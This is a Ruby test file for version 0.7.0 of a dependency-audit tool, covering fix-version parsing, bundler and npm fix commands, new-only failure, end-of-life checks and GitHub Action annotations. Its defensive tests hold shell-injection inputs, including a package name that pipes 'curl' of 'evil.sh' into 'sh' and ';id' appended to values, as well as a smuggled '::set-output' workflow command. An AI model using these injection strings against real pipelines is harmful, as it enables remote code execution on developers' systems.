# frozen_string_literal: true

require_relative "test_helper"
require "tmpdir"
require "json"
require "stringio"
require "fileutils"
require_relative "../docker/action"

# Added in 0.7.0: fixed versions as every scanner writes them, the fix command per package, failing only on new
# findings, end of life of Rails, Django and Python, the projects' own Ruby and Node.js advisories, and the Action.
class Release070Test < Minitest::Test
  EA = ExposureAudit
  RM = EA::Remediation
  RT = EA::Runtimes

  def source(files)
    Dir.mktmpdir do |dir|
      files.each do |name, text|
        FileUtils.mkdir_p(File.dirname(File.join(dir, name)))
        File.write(File.join(dir, name), text)
      end
      yield EA::Source.new(dir), dir
    end
  end

  def finding(id, pkg: "rack", version: "3.2.8", fixed: ["3.2.9"], eco: "RubyGems", file: "Gemfile.lock", by: "osv", **kw)
    EA::Finding.new(id: id, kind: :package, title: "t", severity: kw.delete(:severity) || "HIGH", found_by: [by],
                    affects: [{ package: pkg, version: version, ecosystem: eco, lockfile: file, fixed_in: fixed, parents: [] }.merge(kw)],
                    exposure: { verdict: "Likely", reason: "r", evidence: [] })
  end

  def result(findings, manifests: [], runtimes: [])
    EA::Scanner::Result.new(project: "/srv/shop", source_label: "files on disk", started_at: Time.now, finished_at: Time.now,
                            scans: {}, manifests: manifests, packages: [], findings: findings, runtimes: runtimes, notes: [])
  end

  # ---------------------------------------------------------------- fixed versions

  def test_a_fix_is_read_however_the_scanner_writes_it
    assert_equal "3.3.1", RM.lowest_fix("3.1.2", [">= 3.3.1"], "jwt"), "bundler-audit"
    assert_equal "3.3.1", RM.lowest_fix("3.1.2", ["~> 2.10.3", ">= 3.3.1"], "jwt")
    assert_equal "2.10.3", RM.lowest_fix("2.10.1", ["~> 2.10, >= 2.10.3", ">= 3.3.1"], "jwt")
    assert_equal "4.17.21", RM.lowest_fix("4.17.20", ["lodash@4.17.21"], "lodash"), "npm 7"
    assert_equal "4.17.21", RM.lowest_fix("4.17.20", ["lodash >=4.17.21"], "lodash"), "npm 6"
    assert_equal "7.1.0", RM.lowest_fix("7.0.0", ["@babel/core@7.1.0"], "@babel/core")
    assert_nil RM.lowest_fix("1.0.0", ["react-scripts@5.0.1"], "nth-check"), "another package's version is not this one's"
  end

  def test_a_listed_fix_is_never_called_no_fix_yet
    rows = RM.plan(result([finding("A-1", pkg: "jwt", version: "3.1.2", fixed: ["3.2.0"]), finding("A-2", pkg: "jwt", version: "3.1.2", fixed: [">= 3.3.1"], by: "bundler-audit")]))
    assert_equal "Upgrade to 3.3.1 (fixes all 2)", rows.first[:action]
    npm = finding("A-3", pkg: "nth-check", version: "1.0.0", fixed: ["react-scripts@5.0.1"], eco: "npm", file: "package-lock.json")
    assert_equal "Upgrade react-scripts to 5.0.1", RM.plan(result([npm])).first[:action]
    some = finding("A-4", pkg: "x", version: "1.0.0", fixed: [], eco: "npm", file: "web/package-lock.json", npm_audit_fix: true)
    row = RM.plan(result([some])).first
    assert_equal "Run npm audit fix", row[:action]
    assert_equal "cd web && npm audit fix", row[:fixes].first[:command]
  end

  def test_merging_keeps_a_fix_only_one_database_knows
    a = finding("GHSA-1", fixed: [])
    a.merge!(finding("GHSA-1", fixed: [">= 3.2.9"], by: "bundler-audit"))
    assert_equal [">= 3.2.9"], a.affects.first[:fixed_in]
  end

  # ---------------------------------------------------------------- fix commands

  LOCK = <<-TXT
GEM
  remote: https://rubygems.org/
  specs:
    actionpack (8.1.4)
      rack (>= 2.2.4)
    devise (5.0.3)
      railties (>= 7.0)
    old-server (1.0.0)
      rack (>= 1.0, < 3.2.9)
    rack (3.2.8)
    rails (8.1.4)
      actionpack (= 8.1.4)
      railties (= 8.1.4)
    railties (8.1.4)
      actionpack (= 8.1.4)

DEPENDENCIES
  devise (= 5.0.3)
  rails (~> 8.1.0)
  TXT

  def gem_fix(name, version, target, lock: LOCK, file: "Gemfile.lock")
    m = EA::Lockfiles.parse_gemfile_lock(lock, file, Struct.new(:x) { def read(_) end }.new)
    RM.plan(result([finding("X-1", pkg: name, version: version, fixed: [target], file: file)], manifests: [m])).first[:fixes].first
  end

  def test_bundler_commands_and_what_blocks_them
    assert_equal "bundle update rails --conservative", gem_fix("actionpack", "8.1.4", "8.1.4.1")[:command], "locked in step with rails"
    free = LOCK.sub(/    old-server.*?< 3.2.9\)\n/m, "")
    assert_equal({ file: "Gemfile.lock", command: "bundle update rack --conservative", note: nil }, gem_fix("rack", "3.2.8", "3.2.9", lock: free))
    assert_equal "cd services/api && bundle update rack --conservative", gem_fix("rack", "3.2.8", "3.2.9", lock: free, file: "services/api/Gemfile.lock")[:command]
    held = gem_fix("rack", "3.2.8", "3.2.9")
    assert_nil held[:command]
    assert_match(/\AHeld back by old-server 1.0.0 \(needs rack >= 1.0, < 3.2.9\)/, held[:note])
    pinned = gem_fix("devise", "5.0.3", "5.0.4")
    assert_equal "The Gemfile allows only devise = 5.0.3: change that to allow 5.0.4 first.", pinned[:note]
  end

  def test_a_name_from_a_lockfile_never_becomes_shell_code
    assert_nil gem_fix("rack;curl${IFS}evil.sh|sh", "1.0", "2.0")
    assert_nil gem_fix("rack", "3.2.8", "9.9;id")
    assert_equal "cd a\\;id && bundle update devise --conservative", gem_fix("devise", "5.0.3", "5.0.4", file: "a;id/Gemfile.lock")[:command]
  end

  def test_npm_commands_and_what_blocks_them
    lock = { "packages" => { "" => { "devDependencies" => { "sockjs" => "0.3.24" } },
                             "node_modules/sockjs" => { "version" => "0.3.24", "dependencies" => { "websocket-driver" => "^0.7.4" } },
                             "node_modules/websocket-driver" => { "version" => "0.7.5" } } }
    m = EA::Lockfiles.parse_npm(JSON.generate(lock), "package-lock.json", nil)
    fix = lambda do |name, version, target, direct|
      RM.plan(result([finding("X-1", pkg: name, version: version, fixed: [target], eco: "npm", file: "package-lock.json", direct: direct)], manifests: [m])).first[:fixes].first
    end
    assert_equal "npm install sockjs@0.4.0", fix.call("sockjs", "0.3.24", "0.4.0", true)[:command]
    assert_equal "npm update websocket-driver", fix.call("websocket-driver", "0.7.5", "0.7.6", false)[:command]
    held = fix.call("websocket-driver", "0.7.5", "0.8.3", false)
    assert_nil held[:command]
    assert_includes held[:note], %(Held back by sockjs 0.3.24 (needs websocket-driver ^0.7.4))
    assert_includes held[:note], %("overrides": { "websocket-driver": "0.8.3" })
  end

  def test_npm_ranges
    { "^1.2.3" => %w[1.9.0 2.0.0], "^0.7.4" => %w[0.7.9 0.8.0], "^0.0.3" => %w[0.0.3 0.0.4], "~1.2" => %w[1.2.9 1.3.0], "1.x" => %w[1.5.0 2.0.0],
      ">=1.2 <2" => %w[1.2.0 2.0.0], "1.0.0 - 1.4" => %w[1.4.9 1.5.0], "^1 || ^3" => %w[3.1.0 2.0.0], "1.2.3" => %w[1.2.3 1.2.4], "> 1.2" => %w[1.3.0 1.2.9] }.each do |range, (yes, no)|
      assert_equal true, EA::NpmRange.allows?(range, yes), "#{range} allows #{yes}"
      assert_equal false, EA::NpmRange.allows?(range, no), "#{range} does not allow #{no}"
    end
    assert_nil EA::NpmRange.allows?("github:a/b", "1.0.0")
  end

  # ---------------------------------------------------------------- only new findings

  def test_new_means_an_advisory_the_base_did_not_have_on_that_package
    old = finding("CVE-1", version: "3.2.7")
    assert_equal EA::BaseCompare.keys(old), EA::BaseCompare.keys(finding("CVE-1", version: "3.2.8", file: "b/Gemfile.lock")), "another affected version is not new"
    refute_equal EA::BaseCompare.keys(old), EA::BaseCompare.keys(finding("CVE-2"))
  end

  def test_the_base_scan_runs_only_what_the_findings_need
    config = EA::Config.new("fail_on" => "high", "brakeman" => { "json_file" => "b.json" })
    base = EA::BaseCompare.base_config([finding("CVE-1")], config)
    %w[brakeman bundler_audit npm_audit runtimes exploits exposure gem_diff].each { |s| refute base.scan?(s), s }
    assert base.scan?("gems")
    assert config.scan?("brakeman"), "the run's own settings stay as they are"
    assert EA::BaseCompare.base_config([finding("CVE-1", by: "bundler-audit")], config).scan?("bundler_audit")
    code = EA::BaseCompare.base_config([EA::Finding.new(id: "BRAKEMAN-1", kind: :code, severity: "HIGH")], config)
    assert code.scan?("brakeman")
    assert_nil code["brakeman"]["json_file"], "a result for the new code says nothing about the base"
  end

  def exit_status(findings, settings, compared: nil, history: nil)
    r = result(findings)
    r.compared = compared
    r.history = history
    EA::CLI.new([]).send(:exit_status, r, EA::Config.new(settings))
  end

  def test_exit_status_with_new_only
    known = finding("CVE-1")
    known.in_base = true
    fresh = finding("CVE-2")
    fresh.in_base = false
    cmp = { base: "main", new: 1, known: 1 }
    all = { "fail_on" => "high" }
    only = all.merge("fail_on_new_only" => true)
    assert_equal 1, exit_status([known], all)
    assert_equal 0, exit_status([known], only, compared: cmp)
    assert_equal 1, exit_status([known, fresh], only, compared: cmp)
    e = assert_raises(EA::Error) { exit_status([known], only) }
    assert_match(/nothing to compare with/, e.message, "no base and no last run must not read as nothing new")
  end

  def test_new_only_needs_a_severity
    Dir.mktmpdir do |dir|
      err = StringIO.new
      assert_equal 2, EA::CLI.new([dir, "--new-only"], out: StringIO.new, err: err).run
      assert_includes err.string, "--new-only needs --fail-on"
    end
  end

  # ---------------------------------------------------------------- end of life

  def package(name, version, eco, file)
    EA::Package.new(name: name, version: version, ecosystem: eco, lockfile: file)
  end

  def test_frameworks_come_from_the_lockfiles
    pins = RT.detect_frameworks([package("railties", "8.0.4.1", "RubyGems", "Gemfile.lock"), package("rails", "8.0.4.1", "RubyGems", "Gemfile.lock"),
                                 package("Django", "4.2.1", "PyPI", "ml/requirements.txt"), package("rails", "1.0.0", "npm", "package-lock.json")])
    assert_equal [["rails", "8.0.4.1", ["Gemfile.lock"]], ["django", "4.2.1", ["ml/requirements.txt"]]], pins.map { |p| [p.runtime, p.version, p.where] }
  end

  def test_python_versions
    source(".python-version" => "3.12.4\n", "runtime.txt" => "python-3.11.9\n", "Dockerfile" => "FROM python:3.13-slim\n", "a/.tool-versions" => "python 3.10.1\n",
           "b/.python-version" => "pypy3.10-7.3\n", "docker-compose.yml" => "services:\n  a:\n    image: python:3.9.2-alpine\n") do |src, _|
      assert_equal %w[3.10.1 3.11.9 3.12.4 3.13 3.9.2], RT.detect(src, []).select { |p| p.runtime == "python" }.map(&:version).sort
    end
  end

  def test_a_major_version_older_than_every_listed_line_has_ended
    cycles = [{ "cycle" => "8.1", "eol" => "2027-10-10", "latest" => "8.1.4" }, { "cycle" => "4.2", "eol" => "2017-04-27", "latest" => "4.2.11.3" }]
    assert_equal true, RT.older_than_listed("3.2.22", cycles)[:ended]
    assert_nil RT.older_than_listed("9.0.0", cycles), "newer than the list: not known"
  end

  def test_an_ended_runtime_is_told_to_move_on
    f = EA::Finding.new(id: "CVE-1", kind: :runtime, severity: "HIGH", affects: [{ package: "Ruby", version: "3.2.3", ecosystem: "runtime", fixed_in: [] }])
    rt = [{ label: "Ruby", version: "3.2.3", eol: { line: "3.2", known: true, ended: true, latest: "3.2.11" } }]
    assert_equal "Move to a supported version: 3.2 gets no more fixes (its last patch is 3.2.11)", RM.plan(result([f], runtimes: rt)).first[:action]
  end

  def test_end_of_life_line
    rt = ->(label, line, eol) { { label: label, eol: { line: line, known: true }.merge(eol) } }
    r = result([], runtimes: [rt.call("PostgreSQL", "13", eol: "2025-11-13", ended: true), rt.call("Rails", "8.0", eol: "2027-01-31", ended: false, days_left: 39),
                              rt.call("Ruby", "3.4", eol: "2028-03-31", ended: false, days_left: 460)])
    assert_equal "End of life, no more security fixes: PostgreSQL 13 (2025-11-13) · support ends soon: Rails 8.0 (2027-01-31)", RM.end_of_life(r)
    assert_nil RM.end_of_life(result([]))
  end

  # ---------------------------------------------------------------- Ruby's and Node.js's own advisories

  def pin(runtime, version)
    RT::Pin.new(runtime: runtime, version: version, where: ["x"])
  end

  def test_node_advisories
    list = [{ "cve" => ["CVE-2026-1"], "vulnerable" => "20.x || 22.x", "patched" => "^20.15.1 || ^22.4.1", "description" => "d", "severity" => "medium", "affectedEnvironments" => ["win32"], "ref" => "r" }]
    f = EA::RuntimeAdvisories.node(pin("node", "22.1.0"), list).first
    assert_equal ["CVE-2026-1", "MODERATE", ["22.4.1"]], [f.id, f.severity, f.affects.first[:fixed_in]]
    assert_includes f.summary, "Affects only: win32."
    assert_empty EA::RuntimeAdvisories.node(pin("node", "22.4.1"), list)
    assert_empty EA::RuntimeAdvisories.node(pin("node", "18.0.0"), list)
  end

  def test_ruby_advisories
    list = [{ "cve" => "2026-2", "title" => "t", "patched_versions" => ["~> 3.3.14", ">= 3.4.13"], "cvss_v3" => 9.8 },
            { "cve" => "2013-1", "title" => "t", "patched_versions" => ["~> 1.9.3.392", ">= 2.0.0"] }]
    f = EA::RuntimeAdvisories.ruby(pin("ruby", "3.3.5"), list)
    assert_equal [["CVE-2026-2", "CRITICAL", ["3.3.14", "3.4.13"]]], f.map { |x| [x.id, x.severity, x.affects.first[:fixed_in]] }
    assert_empty EA::RuntimeAdvisories.ruby(pin("ruby", "3.3.14"), list)
    assert_equal ["CVE-2026-2"], EA::RuntimeAdvisories.ruby(pin("ruby", "1.9.3"), list).map(&:id), "a patch level the pin does not say is left out"
  end

  # ---------------------------------------------------------------- the report folder

  def test_a_scan_does_not_read_its_own_last_report
    source("exposure-audit-report/index.html" => "public/old/moment.js", "out/report.md" => "moment.js", "out/notes.md" => "moment.js", "app/a.rb" => "moment.js") do |_, dir|
      config = EA::Config.new("report" => { "output" => "out" })
      src = EA::Scanner.new(dir, config).instance_variable_get(:@source)
      assert_equal %w[app/a.rb out/notes.md], src.grep("moment").map(&:first).sort
    end
  end

  def test_brakeman_has_nothing_to_check_outside_rails
    source("index.js" => "1") do |_, dir|
      r = EA::Scanner.new(dir, EA::Config.new("scans" => Hash[EA::Config::SCANS.map { |s| [s, s == "brakeman"] }])).run
      assert_empty r.notes
      assert_equal :none, RM.coverage(r, EA::Config.new({})).find { |c| c[:scan] == "brakeman" }[:state], "not a warning that something was left unchecked"
    end
  end

  # ---------------------------------------------------------------- job summary and the Action

  def test_summary_page
    f = finding("CVE-1", fixed: ["3.2.9"])
    f.in_base = false
    r = result([f])
    r.compared = { base: "main", new: 1, known: 0 }
    md = EA::Report.new(r, EA::Config.new("fail_on" => "high")).summary_markdown
    assert_includes md, "Compared with main, at high severity or above: 1 new, 0 already there."
    assert_includes md, "### New in this change"
    assert_includes md, "| rack 3.2.8 | Upgrade to 3.2.9"
  end

  def test_action_annotations_cannot_be_broken_by_a_title
    out = StringIO.new
    data = { "compared_with_base" => { "new" => 1 }, "findings" => [
      { "kind" => "package", "in_base" => false, "severity" => "HIGH", "primary_id" => "CVE-1", "title" => "a\n::set-output name=x::1 100%", "exposure_label" => "Really exposed",
        "affects" => [{ "package" => "p,q", "version" => "1", "lockfile" => "Gemfile.lock" }] },
      { "kind" => "package", "in_base" => true, "severity" => "HIGH", "primary_id" => "CVE-2", "title" => "old", "affects" => [] }
    ] }
    EA::Action.new({}, out: out).send(:annotate, data, "web")
    assert_equal ["::error file=web/Gemfile.lock,line=1,title=HIGH CVE-1 p%2Cq 1::a%0A::set-output name=x::1 100%25 (Really exposed)\n"], out.string.lines.to_a
  end

  def test_the_image_leaves_brakeman_out_only_for_scans
    assert_equal %w[version], without_brakeman(%w[version])
    assert_equal ["--brakeman-json", "b.json"], without_brakeman(["--brakeman-json", "b.json"])
  end
end
